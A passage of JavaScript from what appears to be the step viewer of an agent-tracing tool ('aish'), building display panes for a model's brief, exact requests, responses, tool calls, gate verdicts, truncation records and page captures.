    rec(v) { segs.push({ kind: "record", lang: "json", text: ssJson(v) }); },
    // Verbatim external bytes the model did NOT receive — evidence. Shown as-is
    // but tinted like a record, so it never reads as the model's own input.
    raw(t) { segs.push({ kind: "record", text: t === undefined || t === null ? "" : String(t) }); },
    // PAYLOAD that is not here yet: one blob of the exact request, fetched by
    // digest when the pane is painted (ssPaintBody). Until it lands the
    // segment is META saying so — a placeholder never wears payload styling,
    // because payload styling means "the model received this" — and it turns
    // into a `text` segment only with the bytes themselves. A fetch that comes
    // back without them stays meta, in the state's words.
    blob(digest, sig) { segs.push({ kind: "meta", text: "loading the exact bytes…", blob: { digest, sig } }); },
  };
}

function ssBriefSegs(doc, step, b) {
  const brief = (doc.given.briefs || [])[step.ref.brief];
  if (!brief) {
    b.meta(`THE BRIEF — ${SS_STATE_WORDS[doc.given.state] || "not recorded"}`);
    return;
  }
  const options = brief.options || {};
  const head = ["THE BRIEF — what the model was handed"
    + (brief.written_here ? "" : ` (unchanged since turn ${brief.in_force_since} — this is what was still in force)`)];
  head.push(`model ${options.model || "?"} on ${options.provider || "?"} · context ${options.num_ctx || "?"}`
    + (options.window ? ` · window ${ssN(options.window)} (${options.window_source || "recorded"})` : "")
    + ` · thinking ${options.think ? "on" : "off"}`);
  if (options.system_role === "first_only") {
    head.push(`on ${options.provider} the per-task reminder — which carries the rules in force — reached the model as one of your own messages, not as a system instruction`);
  }
  b.meta(...head);
  const system = brief.system || { state: "not_recorded", parts: [] };
  b.meta("SYSTEM TEXT" + (system.state !== "recorded" ? ` — ${SS_STATE_WORDS[system.state] || system.state}` : ""));
  for (const part of system.parts || []) {
    b.meta(`── system message ${part.at} · ${ssN(part.chars)} chars`);
    if (part.state === "recorded") b.text(part.text || "", "markdown");
    else b.meta(SS_STATE_WORDS[part.state] || part.state);
  }
  // The tool MENU is sent to the model (the `tools=` request field — it is why
  // the model can call anything, and it counts toward the input tokens), so
  // the definitions are PAYLOAD. They go as STRUCTURED JSON, so they are shown
  // as that structure VERBATIM — never flattened to a bullet summary, which
  // would invent structure the model never saw and hide the parameters it did.
  // Only the count line and any state note are aish's account (meta).
  const tools = brief.tools || {};
  b.meta(`TOOLS ON THE MENU — ${tools.count === undefined ? "?" : tools.count}`
    + (tools.state !== "recorded" ? ` — ${SS_STATE_WORDS[tools.state] || tools.state}` : ""));
  if (tools.entries && tools.entries.length) {
    b.text(ssJson(tools.entries), "json");
  } else if (tools.names && tools.names.length) {
    b.meta("names only — the menu's bytes are gone: " + tools.names.join(", "));
  }
  const rules = doc.given.rules || {};
  const bound = ((rules.groups || {}).bind) || [];
  if (rules.state === "recorded") {
    const rows = [`RULES BOUND — ${bound.length}`];
    for (const row of bound) rows.push(`· ${row.rule}: ${ssJson((row.binding || {}).obligations || [])}`);
    b.meta(...rows);
  }
  for (const record of doc.given.context.records || []) {
    const preload = record.preload || {};
    b.meta(`KNOWLEDGE — ${((record.index || {}).items || []).length} offered, ${preload.count || 0} injected`
      + (preload.names && preload.names.length ? `: ${preload.names.join(", ")}` : ""));
  }
  for (const trim of doc.given.trims || []) {
    b.meta(`SEED TRIM — ${trim.affected} earlier result(s) were stubbed before the model was called at all`
      + (trim.stubbed ? `: ${trim.stubbed.map((x) => `${x.tool} (#${x.at})`).join(", ")}` : "; which ones was not recorded"));
  }
}

function ssCostMeta(doc, step) {
  const cost = ssCostOf(doc, step);
  const lines = [];
  if (!cost) {
    if ((doc.context_cost || {}).state === "not_recorded") {
      lines.push("what filled this call is not recorded — the messages carry no model-call stamp");
    }
    return lines;
  }
  const by = cost.by_where || {};
  const side = (key) => by[key] ? `${ssN(by[key].chars)} chars in ${by[key].items}` : "0";
  lines.push(`measured: ${ssN(cost.accounted_chars)} chars in front of this call`
    + ` (${cost.added_chars >= 0 ? "+" : ""}${ssN(cost.added_chars)} since the previous)`);
  lines.push(`  carried from earlier turns ${side("carried")} · this turn ${side("turn")}`
    + ` · system text ${side("system")} · tool menu ${side("tools")}`);
  const reported = cost.reported || {};
  const keys = Object.keys(reported);
  if (keys.length) {
    lines.push(`reported by the provider: ${keys.map((k) => `${ssN(reported[k])} ${k}`).join(" · ")}`
      + (cost.chars_per_token ? ` · ${cost.chars_per_token} chars per input token` : ""));
  } else {
    lines.push("tokens: not reported by the provider for this call");
  }
  if (cost.unmeasured && cost.unmeasured.length) lines.push(`unmeasured: ${cost.unmeasured.join("; ")}`);
  return lines;
}

function ssContextSegs(doc, step, whole) {
  const ctx = step.context || { new: [], in_front: [], unstamped: 0, stubbed: [] };
  const k = step.model_call;
  if (ctx.source === "sent") {
    const call = ssSentCall(doc, step);
    if (call) return ssSentSegs(doc, step, call, whole);
  }
  const b = ssSegs();
  const head = [];
  if (whole) head.push(`THE WHOLE CONTEXT OF MODEL CALL ${k}`);
  else head.push(k > 1 ? `WHAT CHANGED SINCE MODEL CALL ${k - 1}` : "WHAT MODEL CALL 1 STARTED FROM");
  // Whatever the step says its source is, what THIS builder draws is the
  // reconstruction, and it is labelled as one. A step that claims an exact
  // request the document does not carry says that too, rather than wearing
  // the exact request's label over reconstructed contents.
  head.push("reconstructed from the message records and the brief — not the request as it left aish"
    + (ctx.source === "sent"
      ? "; the record says the exact request of this call exists, but this document does not carry it"
      : ", which is not recorded for this call"));
  if (step.numbering === "inferred") head.push("this call's number is inferred from the order the log was written");
  head.push(...ssCostMeta(doc, step));
  b.meta(...head);
  if (!whole) {
    if (ctx.brief_changed) b.meta("what the model was handed CHANGED at this call — the brief is in the whole context");
    if (ctx.stubbed.length) {
      b.meta(`stubbed before this call: ${ctx.stubbed.map((x) => `${x.tool} (#${x.at})`).join(", ")}`
        + " — results the model had already read were replaced with a stub");
    }
    b.meta(`NEW TO THIS CALL — ${ctx.new.length} message(s)`
      + (!ctx.new.length ? (k > 1 ? " · no message record is new to this call" : " · no message record precedes this call") : ""));
    for (const index of ctx.new) {
      const m = ssMessage(doc, index);
      if (!m) continue;
      b.meta(ssMsgHead(m));
      if (m.text) b.text(m.text, "auto");
      else b.meta("(this message had no text content)");
    }
    if (ctx.unstamped) {
      b.meta(`${ctx.unstamped} message(s) in this turn carry no model-call stamp and cannot be placed`);
    }
    const older = ctx.in_front.length - ctx.new.length;
    b.meta(`${ctx.in_front.length} message(s) of this turn were in front of this call`
      + (older > 0 ? ` — ${older} from earlier calls; the whole context is one tap away` : "")
      + (ctx.in_front.length === 0 && k > 1 ? " — none placed" : ""));
  } else {
    ssBriefSegs(doc, step, b);
    const cost = ssCostOf(doc, step);
    const carried = cost && cost.by_where && cost.by_where.carried;
    b.meta("MESSAGES FROM EARLIER TURNS", carried
      ? `${carried.items} message(s), ${ssN(carried.chars)} chars, carried from earlier turns of this chat are in front of this call and are not in this document — open those turns to read them`
      : "how much earlier history was in front of this call is not recorded");
    b.meta(`MESSAGES OF THIS TURN IN FRONT OF THIS CALL — ${ctx.in_front.length}`);
    for (const index of ctx.in_front) {
      const m = ssMessage(doc, index);
      if (!m) continue;
      b.meta(ssMsgHead(m) + (ctx.new.includes(index) ? " · new to this call" : ""));
      if (m.text) b.text(m.text, "auto");
      else b.meta("(this message had no text content)");
    }
    if (ctx.unstamped) {
      b.meta(`${ctx.unstamped} message(s) in this turn carry no model-call stamp and cannot be placed`);
    }
  }
  return b.segs;
}

// ---- the exact request (#352 slice 2) ---------------------------------------
// What the `sent` record has: the request AS IT LEFT AISH, message by message
// in the provider's own roles, each read back by digest from the chat's
// evidence store. Nothing here is reconstructed: the headers are the
// manifest's own facts (role, tool, size, state), the bytes are the blob. Each
// provider message is its OWN payload segment — the provider received them as
// separate units, and joining them would invent a structure it never saw.

function ssBlobWords(doc, state) {
  if (state === "evicted" && (doc.sent || {}).evicted_on) return `evicted on ${doc.sent.evicted_on} — the bytes of this chat's evidence were dropped`;
  return SS_BLOB_WORDS[state] || String(state || "?");
}

function ssSentMsgHead(doc, m) {
  const who = m.role + (m.tool_name ? ` · ${m.tool_name}` : (m.tool_names && m.tool_names.length ? ` · ${m.tool_names.join(", ")}` : ""));
  let head = `── message ${m.at} · ${who} · ${ssN(m.chars)} chars · ${ssBlobWords(doc, m.state)}`;
  if (m._new) head += " · new to this request";
  if (m.stub) head += " · a trimmer's STUB — the model got this stub here, not the result it replaced";
  if (m.scrubbed) head += ` · ${m.scrubbed} secret(s) scrubbed from the stored copy — the bytes sent differ from the bytes below only there`;
  if (Array.isArray(m.origin)) head += ` · merged from aish-side messages #${m.origin.join(", #")}`;
  else if (m.origin !== undefined && m.origin !== null) head += ` · from aish-side message #${m.origin}`;
  return head;
}

// One provider message: its header (meta), its bytes (payload, by digest) or
// the words for why there are none, and any media it carried.
function ssSentMessage(doc, b, m) {
  b.meta(ssSentMsgHead(doc, m));
  if (m.state === "recorded") b.blob(m.digest, m.sig);
  else if (m.state === "empty") b.meta("this message had no bytes");
  else b.meta(`no bytes to show — ${ssBlobWords(doc, m.state)}`);
  for (const item of m.media || []) {
    const name = String(item.path || "").split("/").pop() || String(item.path || "?");
    b.meta(`carried ${name} (${ssN(item.bytes)} bytes) — never stored: a picture or document the request carried as base64; the bytes are not in the text store, and a placeholder stands where they were in the message above`);
  }
}

function ssSentSegs(doc, step, call, whole) {
  const k = step.model_call;
  const b = ssSegs();
  const prev = ssSentPrev(doc, call);
  const head = [];
  if (whole) head.push(`THE EXACT REQUEST OF MODEL CALL ${k}`);
  else head.push(prev ? `WHAT CHANGED SINCE MODEL CALL ${prev.model_call} — the exact request delta` : `WHAT MODEL CALL ${k} SENT — the exact request`);
  head.push("the request as it left aish, exact — read back by digest from the record of what the provider was handed, not reconstructed");
  head.push(`${call.provider || "?"} · ${call.model || "?"} · ${call.messages.length} message(s) · ${ssN(call.chars)} chars · request digest ${String(call.request || "").slice(0, 12)}…`);
  if (call.state === "evicted") head.push(ssBlobWords(doc, "evicted") + " — the manifest below is intact; the bytes are not");
  else if (call.state === "purged") head.push("some of the bytes were recorded, then deleted — the manifest below is intact");
  if (step.numbering === "inferred") head.push("this call's number is inferred from the order the log was written");
  head.push(...ssCostMeta(doc, step));
  b.meta(...head);
  const before = new Set((prev ? prev.messages : []).map((m) => m.digest));
  if (!whole) {
    const fresh = call.messages.filter((m) => !before.has(m.digest));
    const gone = prev ? prev.messages.filter((m) => !call.messages.some((c) => c.digest === m.digest)).length : 0;
    if (prev) {
      const menu = (call.tools || {}).digest === (prev.tools || {}).digest ? "the same tool menu" : "a CHANGED tool menu — it is in the whole context";
      const sys = call.system || prev.system
        ? (((call.system || {}).digest === (prev.system || {}).digest) ? " · the same system parameter" : " · a CHANGED system parameter — it is in the whole context")
        : "";
      b.meta(`${menu}${sys}`);
      if (gone) b.meta(`${gone} message(s) of the previous request are not in this one byte for byte — whatever stands in their place is among the new ones below`);
    } else {
      b.meta("no earlier request of this turn is on record — every message of this one is new");
    }
    b.meta(`NEW TO THIS REQUEST — ${fresh.length} message(s), by digest against the previous request`
      + (!fresh.length ? " · every message was sent byte for byte before" : ""));
    for (const m of fresh) ssSentMessage(doc, b, m);
    if (prev) b.meta(`${call.messages.length - fresh.length} message(s) of this request were sent before, unchanged; the whole request is one tap away`);
  } else {
    b.meta("REQUEST OPTIONS — the request's other top-level fields, as recorded");
    b.rec(call.options || {});
    const system = call.system;
    if (system) {
      b.meta(`SYSTEM PARAMETER — ${ssN(system.chars)} chars · ${ssBlobWords(doc, system.state)}`,
        "this provider carries the system text as a top-level parameter of the request, hoisted out of the messages — it is what the model is instructed with"
        + (Array.isArray(system.origin) && system.origin.length ? ` (hoisted from aish-side message${system.origin.length > 1 ? "s" : ""} #${system.origin.join(", #")})` : "")
        + (system.scrubbed ? ` · ${system.scrubbed} secret(s) scrubbed from the stored copy` : ""));
      if (system.state === "recorded") b.blob(system.digest, system.sig);
      else b.meta(`no bytes to show — ${ssBlobWords(doc, system.state)}`);
    }
    const tools = call.tools || { state: "empty" };
    if (tools.state === "empty") {
      b.meta("TOOLS — none were sent with this request");
    } else {
      b.meta(`TOOLS SENT — ${tools.count === undefined ? "?" : tools.count} · ${ssN(tools.chars)} chars · ${ssBlobWords(doc, tools.state)}`
        + (tools.scrubbed ? ` · ${tools.scrubbed} secret(s) scrubbed from the stored copy` : ""),
      "the tool menu travels beside the messages (the `tools` field) and counts toward the input tokens; below is its JSON verbatim");
      if (tools.state === "recorded") b.blob(tools.digest, tools.sig);
      else b.meta(`no bytes to show — ${ssBlobWords(doc, tools.state)}`);
    }
    b.meta(`MESSAGES — ${call.messages.length}, in the order sent`
      + (prev ? "; new against the previous request is marked" : ""));
    for (const m of call.messages) ssSentMessage(doc, b, prev && !before.has(m.digest) ? { ...m, _new: true } : m);
  }
  return b.segs;
}

function ssResponseSegs(doc, step) {
  const th = ssThought(doc, step);
  const b = ssSegs();
  if (th) {
    b.meta("REASONING" + (th.synthesized ? " — the text below is aish's own sentence, not the model's" : ""));
    if (th.text) b.text(th.text, "markdown");
    else b.meta("this call recorded no thinking");
    if (th.truncated) b.meta(`… ${ssN(th.truncated)} characters were cut from this record by ${th.cap_source || "a cap"}`);
    b.meta("SAID");
    if (th.said) b.text(th.said, "markdown");
    else b.meta("nothing was said on this call");
    if (th.said_truncated) b.meta(`… ${ssN(th.said_truncated)} characters were cut from this record`);
    const tail = [];
    if (th.stop) tail.push(`stop reason: ${th.stop}`);
    if (th.blocks && th.blocks.length) tail.push(`provider blocks: ${th.blocks.join(", ")}`);
    if (th.malformed && th.malformed.length) tail.push(`arguments did not parse for: ${th.malformed.join(", ")}`);
    if (tail.length) b.meta(...tail);
  } else if (step.fragment) {
    b.meta(SS_STATE_WORDS.fragments);
    b.text(step.fragment, "markdown");
  } else {
    b.meta(SS_STATE_WORDS[doc.thought.state] || "no response was recorded for this call");
  }
  const issued = ssIssued(doc, step);
  b.meta(`TOOL CALLS ISSUED — ${issued.length}`);
  for (const s of issued) {
    const c = ssCallOf(doc, s);
    b.meta(`→ ${s.name} (tool call ${s.call})`);
    if (c && c.args_state === "recorded") b.text(ssJson(c.args), "json");
    else b.meta(SS_STATE_WORDS.not_recorded);
  }
  // THE COMPLETE RESPONSE (#355): everything the model produced, stored
  // whole at the seam — so a response content type nothing above parses is
  // still here, verbatim. The reasoning / said / tool-calls above are AISH'S
  // PARSE of it (the readable view); this is the source they were read from.
  // Fetched by digest via /evidence, its state said in words when gone.
  const received = ssReceivedCall(doc, step);
  if (received) {
    b.meta("THE COMPLETE RESPONSE — everything the model produced, verbatim"
      + " (the reasoning, said and tool calls above are aish's parse of this)");
    if (received.state === "recorded" && received.digest) b.blob(received.digest, received.sig);
    else b.meta(ssBlobWords(doc, received.state));
  }
  if (step.is_last) {
    const produced = doc.produced || {};
    b.meta("WHAT IT ANSWERED");
    if (produced.answer) b.text(produced.answer, "markdown");
    else b.meta(SS_STATE_WORDS[produced.answer_state] || "no answer was recorded for this turn");
    const verify = produced.verify || {};
    const tail = [];
    for (const gate of verify.stopped || []) tail.push(`held by ${gate.rule || "a check"}`);
    for (const gate of verify.advised || []) tail.push(`delivered with a note from ${gate.rule || "a check"}`);
    if (verify.passed) tail.push(`${verify.passed} check(s) passed`);
    if (produced.status === null || produced.status === undefined) {
      tail.push("no end was recorded for this task — it was interrupted, or it is still running");
    } else if (produced.status !== "ok") {
      tail.push(`the task ended ${produced.status}: ${produced.error || ""}`);
    }
    if (tail.length) b.meta(...tail);
  }
  return b.segs;
}

// ---- pane segments: tool call -----------------------------------------------

function ssCallSegs(doc, step) {
  const c = ssCallOf(doc, step);
  const b = ssSegs();
  if (!c) { b.meta("the record has no call for this step"); return b.segs; }
  const head = [`${c.name}` + (c.completed ? "" : " — proposed, and no result was recorded")];
  if (SS_PLACEMENT_WORDS[step.placement]) head.push(SS_PLACEMENT_WORDS[step.placement]);
  b.meta(...head);
  b.meta("ARGUMENTS — as the model emitted them");
  if (c.args_state === "recorded") b.text(ssJson(c.args), "json");
  else b.meta(SS_STATE_WORDS.not_recorded);
  if (c.args_truncated) {
    b.meta(`… ${ssN(c.args_truncated)} characters of these arguments were cut from the record by ${c.cap_source || "a cap"} (applied per argument value)`);
  }
  if (c.command) { b.meta("COMMAND AS RUN"); b.text(c.command, "plain"); }
  const decision = ["DECISION",
    c.decision ? `${c.decision}` : "no decision recorded on the step (auto-approved, or a tool with no gate)"];
  if (c.verdict_by) decision.push(`verdict by: ${c.verdict_by}`);
  if (c.comment) decision.push(`you said: ${c.comment}`);
  if (c.replaces) decision.push(`proposed after the held call ${c.replaces}`);
  b.meta(...decision);
  const gates = c.gates || [];
  const refused = c.refused || [];
  const allowed = gates.length - refused.length;
  b.meta(`GATE VERDICTS — ${gates.length}` + (allowed ? ` (${allowed} allowed, collapsed)` : "")
    + (!gates.length ? " · no gate verdict was recorded for this call" : ""));
  for (const gate of refused) b.rec(gate);
  return b.segs;
}

function ssShownText(doc, step) {
  const c = ssCallOf(doc, step);
  if (!c) return "";
  const how = step.ref.shown_how;
  if (how === "step_output") return c.output || "";
  if (how === "step_error") return c.error || "";
  const m = ssMessage(doc, step.ref.shown);
  return m ? m.text : "";
}

function ssResultSegs(doc, step) {
  const c = ssCallOf(doc, step);
  const b = ssSegs();
  if (!c) { b.meta("the record has no call for this step"); return b.segs; }
  const how = step.ref.shown_how;
  b.meta("WHAT THE MODEL WAS GIVEN — " + (SS_SHOWN_WORDS[how] || how));
  if (!c.completed) b.meta("the call never completed, so nothing came back");
  else if (how !== "not_matched") {
    const shown = ssShownText(doc, step);
    if (shown) b.text(shown, "auto");
    else b.meta("(the model was given an empty result)");
  }
  if (c.bytes !== null && c.bytes !== undefined) b.meta(`payload before any cut: ${ssN(c.bytes)} bytes`);
  const cut = c.truncation || {};
  const lines = ["TRUNCATION"];
  if (!Object.keys(cut).length) lines.push("no truncation block was recorded for this call");
  else {
    lines.push(`cut by ${cut.truncator || "a cap"}: kept ${ssN(cut.kept)} chars, omitted ${ssN(cut.omitted)}`
      + (cut.cap_source ? ` (${cut.cap_source})` : ""));
    lines.push(cut.offered
      ? `a continuation was offered (${cut.continuation || "?"})`
      : "no continuation was offered — the rest could not be read back");
    if (step.continuation_read === true) lines.push("the continuation was read back in this turn");
    else if (step.continuation_read === false) lines.push("nothing read the continuation back in this turn");
  }
  if (c.read) lines.push(`this call read back the continuation ${c.read}`);
  lines.push("NOT RECORDED YET", "the whole output before any cut: not recorded (part 3 of #352)");
  // Joined by call id, the text above IS the result as it was appended for
  // the model; only the preview joins are a copy that can differ from it.
  if (how !== "message_by_call") {
    lines.push("the text exactly as it was sent to the model: not recorded (part 2 of #352) — the text above is the record's copy");
  }
  b.meta(...lines);
  return b.segs;
}

function ssPageBefore(c) {
  if (!c || !c.frame || c.frame_state !== "recorded") return null;
  return framePicture(c.frame, "the page as aish read it");
}

function ssPageSegs(doc, step) {
  const c = ssCallOf(doc, step);
  const b = ssSegs();
  if (!c) { b.meta("the record has no call for this step"); return b.segs; }
  const lines = ["THE PICTURE"];
  if (c.frame && c.frame_state === "recorded") lines.push(`the page at the moment the model was shown it: ${c.frame}`);
  else if (c.frame) lines.push(`a picture was recorded at ${c.frame} and the store has since cleared it (purged)`);
  else if (c.frame_skipped) lines.push((typeof FRAME_ABSENT === "object" && FRAME_ABSENT[c.frame_skipped]) || `no picture — ${c.frame_skipped}`);
  else lines.push("no picture and no reason recorded — a log written before frames, or a tool with no page");
  if (c.frame_url) {
    lines.push(c.frame_from
      ? `${c.frame_url} — aish was on ${c.frame_from} before this`
      : `${c.frame_url} — the address did not change`);
  }
  if (c.covered && c.covered.by) {
    lines.push(`a click could not land — the page had "${c.covered.by}" on top of the control`
      + (c.covered.dismissed ? " — aish dismissed it and clicked again" : ""));
  }
  b.meta(...lines);
  if (c.problem) { b.meta("AISH'S OWN OBSERVATION"); b.text(c.problem, "plain"); }
  if (c.unchanged) b.meta("nothing on the page changed when aish did this");
  b.meta("THE PAGE'S WORDS — what it wrote to its own console (not aish's)");
  if (c.console && c.console.length) b.text(c.console.join("\n"), "plain");
  else if (c.console) b.meta("the page wrote nothing");
  else b.meta("not recorded for this call");
  const signin = c.signin;
  if (signin && signin.host) {
    const rows = [`SIGN-IN ATTEMPT AT ${signin.host} — a page of its own, not the one above`];
    rows.push(signin.ok === true ? "the session was seen to come up"
      : signin.ok === false ? "the session was not seen to come up"
        : "whether the session came up was not recorded");
    if (signin.verdict_said) rows.push(`verdict: ${signin.verdict_said} (${signin.verdict})`);
    else if (signin.ok === false) rows.push("no verdict was recorded for this attempt — either it ended before aish judged it, or this log predates the record");
    for (const said of signin.observed_said || []) rows.push(`· ${said}`);
    if (signin.frame) rows.push(`its picture: ${signin.frame}` + (signin.frame_state === "purged" ? " (purged)" : ""));
    else if (signin.frame_skipped) rows.push((typeof FRAME_ABSENT === "object" && FRAME_ABSENT[signin.frame_skipped]) || `no picture — ${signin.frame_skipped}`);
    if (signin.covered) rows.push(`a click could not land — the page had "${signin.covered}" on top of the control`);
    b.meta(...rows);
    if (signin.console && signin.console.length) {
      b.meta("the sign-in page's words — its own console (recorded for you; the model was never given the sign-in page):");
      b.raw(signin.console.join("\n"));
    }
  }
  if (c.phases) { b.meta("WHERE THE SECONDS WENT (ms)"); b.rec(c.phases); }
  return b.segs;
}

function ssEventSegs(doc, step) {
  const b = ssSegs();
  const facts = (step.facts || []).map((fact) => `${fact.k}: ${fact.v}`);
  if (facts.length) b.meta(...facts);
  if (step.kind === "steering") { b.meta("YOU TYPED"); b.text(step.text || "", "markdown"); }
  else if (step.kind === "outcome") {
    const [, , title, sub] = outcomeView(step.record || {});
    b.meta("WHAT CAME OF IT", title + (sub ? ` — ${sub}` : ""));
    b.meta("THE RECORD");
    b.rec(step.record || {});
  } else if (step.kind === "harness") {
    // Exactly what the model was handed, never rendered as markdown: the note
    // is shown as the bytes it was, so what you read is what it read.
    b.meta("WHAT AISH TOLD THE MODEL");
    b.text(step.text || "", "plain");
    b.meta("THE RECORD");
    b.rec(step.record || {});
  } else if (step.kind === "model_error") {
    const record = step.record || {};
    if (record.text) { b.meta("WHAT THE PROVIDER SAID"); b.text(record.text, "plain"); }
    if (record.truncated) b.meta(`… ${ssN(record.truncated)} characters were cut by ${record.cap_source || "a cap"}`);
    b.meta("THE RECORD");
    b.rec(record);
  } else if (step.kind === "trim") {
    b.meta("THE RECORD");
    b.rec(step.record || {});
  } else if (step.kind === "repeat_nudge") {
    const record = step.record || {};
    if (record.sent) { b.meta("WHAT AISH TOLD THE MODEL"); b.text(record.text || "", "plain"); }
    b.meta("THE RECORD");
    b.rec(record);
  } else if (step.kind === "retry") {
    const record = step.record || {};
    b.meta(record.continued ? "continued from what it had already done"
                            : "its records are kept, superseded", "THE RECORD");
    b.rec(step.record || {});
  } else if (step.kind === "model_switch") {
    b.meta("THE RECORD");
    b.rec(step.record || {});
  } else if (step.kind === "brief_changed") {
    b.meta("the brief this call was handed is in that model call's whole context");
  } else if (step.kind === "knowledge") {
    ssKnowledgeSegs(step, b);
  }
  return b.segs;
}

// The pre-flight recall as a pane (#386): each item with the retrieval numbers
// the record kept for it (#183), then the text it was injected AS. That text is
// the per-task system message — the step says how it was located (by the digest
// the record stamped, #396, or by position on an older log) — and
// it carried the time note and the rules in force in the same message, so it
// is shown WHOLE and labelled as the message, never cut down to "the knowledge"
// (fidelity: payload is shown exactly as the model received it). Where the
// record cannot answer, the pane says which of the states it is in.
function ssKnowledgeSegs(step, b) {
  const items = step.items || [];
  const rows = ["RECALLED — each item as the record scored it"];
  for (const it of items) {
    const nums = [];
    if (it.sim !== undefined && it.sim !== null) nums.push(`sim ${it.sim}`);
    if (it.rail !== undefined && it.rail !== null) nums.push(`rail ${it.rail}`);
    if (it.score !== undefined && it.score !== null) nums.push(`score ${it.score}`);
    rows.push(`· ${it.label || "?"} (${it.kind || "?"})` + (nums.length ? ` · ${nums.join(" · ")}` : ""));
  }
  if (!items.length) rows.push("the record lists no items");
  b.meta(...rows);
  const reminder = step.reminder || { state: "not_recorded" };
  if (reminder.state === "recorded") {
    const role = SS_REMINDER_ROLE_WORDS[reminder.system_role]
      || "the per-task reminder that carried it — its role on the wire was not recorded";
    const join = SS_REMINDER_JOIN_WORDS[reminder.located]
      || "located on this turn's brief — how, this reader cannot say";
    b.meta(
      `THE TEXT INJECTED — ${role}; whole: the time note and the rules in force ride in the same message`,
      `${join}: aish's message at ${reminder.at} · ${ssN(reminder.chars)} chars`,
    );
    if (reminder.text) b.text(reminder.text, "markdown");
    else b.meta("recorded, and it was empty");
  } else {
    const words = (reminder.state === "not_recorded" && SS_REMINDER_WORDS[reminder.why])
      || SS_REMINDER_WORDS[reminder.state] || SS_STATE_WORDS[reminder.state] || reminder.state;
    b.meta("THE TEXT INJECTED — " + words);
  }
  b.meta("THE RECORD");
  b.rec(step.record || {});
}

// Every pane of a step, as a SEGMENT LIST. `before` is a node drawn ABOVE the
// segments — the page's picture through the trace card's own `framePicture`,
// so there is one answer to which pictures may load. `more` is the pane's
// other reading, the whole context, one tap away.
function ssPanes(doc, step) {
  const out = [];
  for (const name of step.panes || []) {
    if (name === "context") {
      out.push({ name, label: SS_PANE_LABELS[name], segs: ssContextSegs(doc, step, false),
                 more: { label: "whole context", segs: ssContextSegs(doc, step, true) } });
    } else if (name === "response") out.push({ name, label: SS_PANE_LABELS[name], segs: ssResponseSegs(doc, step) });
    else if (name === "call") out.push({ name, label: SS_PANE_LABELS[name], segs: ssCallSegs(doc, step) });
    else if (name === "result") out.push({ name, label: SS_PANE_LABELS[name], segs: ssResultSegs(doc, step) });
    else if (name === "page") {
      out.push({ name, label: SS_PANE_LABELS[name], segs: ssPageSegs(doc, step),
                 before: ssPageBefore(ssCallOf(doc, step)) });
    } else out.push({ name, label: SS_PANE_LABELS[name] || name, segs: ssEventSegs(doc, step) });
  }
  return out;
}

// One line per pane for the row's in-place summary: what is in it, and how big.
function ssPaneBrief(doc, step, pane) {
  if (pane === "context") {
    const cost = ssCostOf(doc, step);
    const ctx = step.context || { new: [] };
    const sent = ctx.source === "sent" ? ssSentCall(doc, step) : null;
    if (sent) {
      const prev = ssSentPrev(doc, sent);
      const before = new Set((prev ? prev.messages : []).map((m) => m.digest));
      const fresh = sent.messages.filter((m) => !before.has(m.digest)).length;
      return `exact request · ${sent.messages.length} message(s), ${ssN(sent.chars)} chars · ${fresh} new`;
    }
    return (cost ? `${ssN(cost.accounted_chars)} chars in front · ` : "")
      + `${ctx.new.length} new message(s)`
      + (ctx.stubbed && ctx.stubbed.length ? ` · ${ctx.stubbed.length} stubbed` : "");
  }
  if (pane === "response") {
    const th = ssThought(doc, step);
    const issued = ssIssued(doc, step).length;
    if (!th) return (step.fragment ? "a fragment" : (SS_STATE_WORDS[doc.thought.state] || "not recorded"))
      + ` · ${issued} tool call(s)`;
    return `reasoning ${ssN((th.text || "").length)} chars · said ${ssN((th.said || "").length)} · ${issued} tool call(s)`;
  }
  const c = ssCallOf(doc, step);
  if (pane === "call") {
    if (!c) return "not in the record";
    return (c.args_state === "recorded" ? `args ${ssN(ssJson(c.args).length)} chars` : "args not recorded")
      + (c.decision ? ` · ${c.decision}` : "")
      + (c.verdict_by ? ` · by ${c.verdict_by}` : "")
      + ((c.refused || []).length ? ` · ${c.refused.length} refused` : "");
  }
  if (pane === "result") {
    if (!c) return "not in the record";
    const cut = c.truncation || {};
    return `${ssN(ssShownText(doc, step).length)} chars`
      + (step.ref.shown_how === "not_matched" ? " (not matched)" : "")
      + (cut.omitted ? ` · ${ssN(cut.omitted)} omitted by ${cut.truncator || "a cap"}` : "")
      + (step.continuation_read === false ? " · continuation unread" : "");
  }
  if (pane === "page") {
    if (!c) return "not in the record";
    const bits = [];
    if (c.frame) bits.push(c.frame_state === "recorded" ? "picture" : "picture purged");
    else if (c.frame_skipped) bits.push("no picture");
    if (c.console) bits.push(`console ${c.console.length} line(s)`);
    if (c.signin && c.signin.host) bits.push(`sign-in at ${c.signin.host}`);
    if (c.covered && c.covered.by) bits.push("covered");
    if (c.problem) bits.push("problem");
    if (c.phases) bits.push("phases");
    return bits.join(" · ") || "recorded";
  }
  return (step.facts || []).map((f) => `${f.k} ${f.v}`).join(" · ");
}

// ---- the surface ----------------------------------------------------------

function ssIsOpen() { return !!ssView || ssLoading; }

// The placeholder, shown at ONCE on a tap (#UX): the record is a server fetch
// that takes a second or three, and until this the box only appeared AFTER it
// resolved — so a tap sat with no feedback. It clears everything an earlier
// view painted into the chrome (count, tabs, findings, notes), or the reader
// sees "Step 4 of 13" and "3 worth a look" from a turn he is not opening.
function ssShowLoading() {
  const box = $("step-screen");
  if (!box) return false;
  ssResetView();
  ssLoading = true;
  const icon = $("ss-icon");
  if (icon) icon.innerHTML = "";
  $("ss-title").textContent = "opening step…";
  $("ss-count").textContent = "";
  $("ss-prev").disabled = true;
  $("ss-next").disabled = true;
  $("ss-facts").textContent = "";
  $("ss-panes").textContent = "";
  const note = $("ss-note");
  note.textContent = "";
  note.hidden = true;
  $("ss-findings").hidden = true;
  $("ss-find").value = "";
  const findCount = $("ss-find-count");
  if (findCount) findCount.textContent = "";
  const content = $("ss-content");
  if (content) {
    content.textContent = "";
    const wrap = document.createElement("div");
    wrap.className = "ss-loading";
    const spinner = document.createElement("span");
    spinner.className = "ss-spinner";
    wrap.append(spinner, document.createTextNode(" opening the record…"));
    content.appendChild(wrap);
  }
  box.hidden = false;
  ssFitChrome();
  return true;
}

// Every open that waits on the record goes through here: the placeholder goes
// up, `read(signal)` fetches, and `land(doc)` paints — but only if this is
// still the open in flight. A failure takes the placeholder down and says why
// (L7); an abort is the reader's own close, or a newer tap, and says nothing.
// Resolves once the answer has landed or been dropped.
function ssOpenPending(read, land) {
  if (ssAbort) ssAbort.abort();
  const ctl = new AbortController();
  ssAbort = ctl;
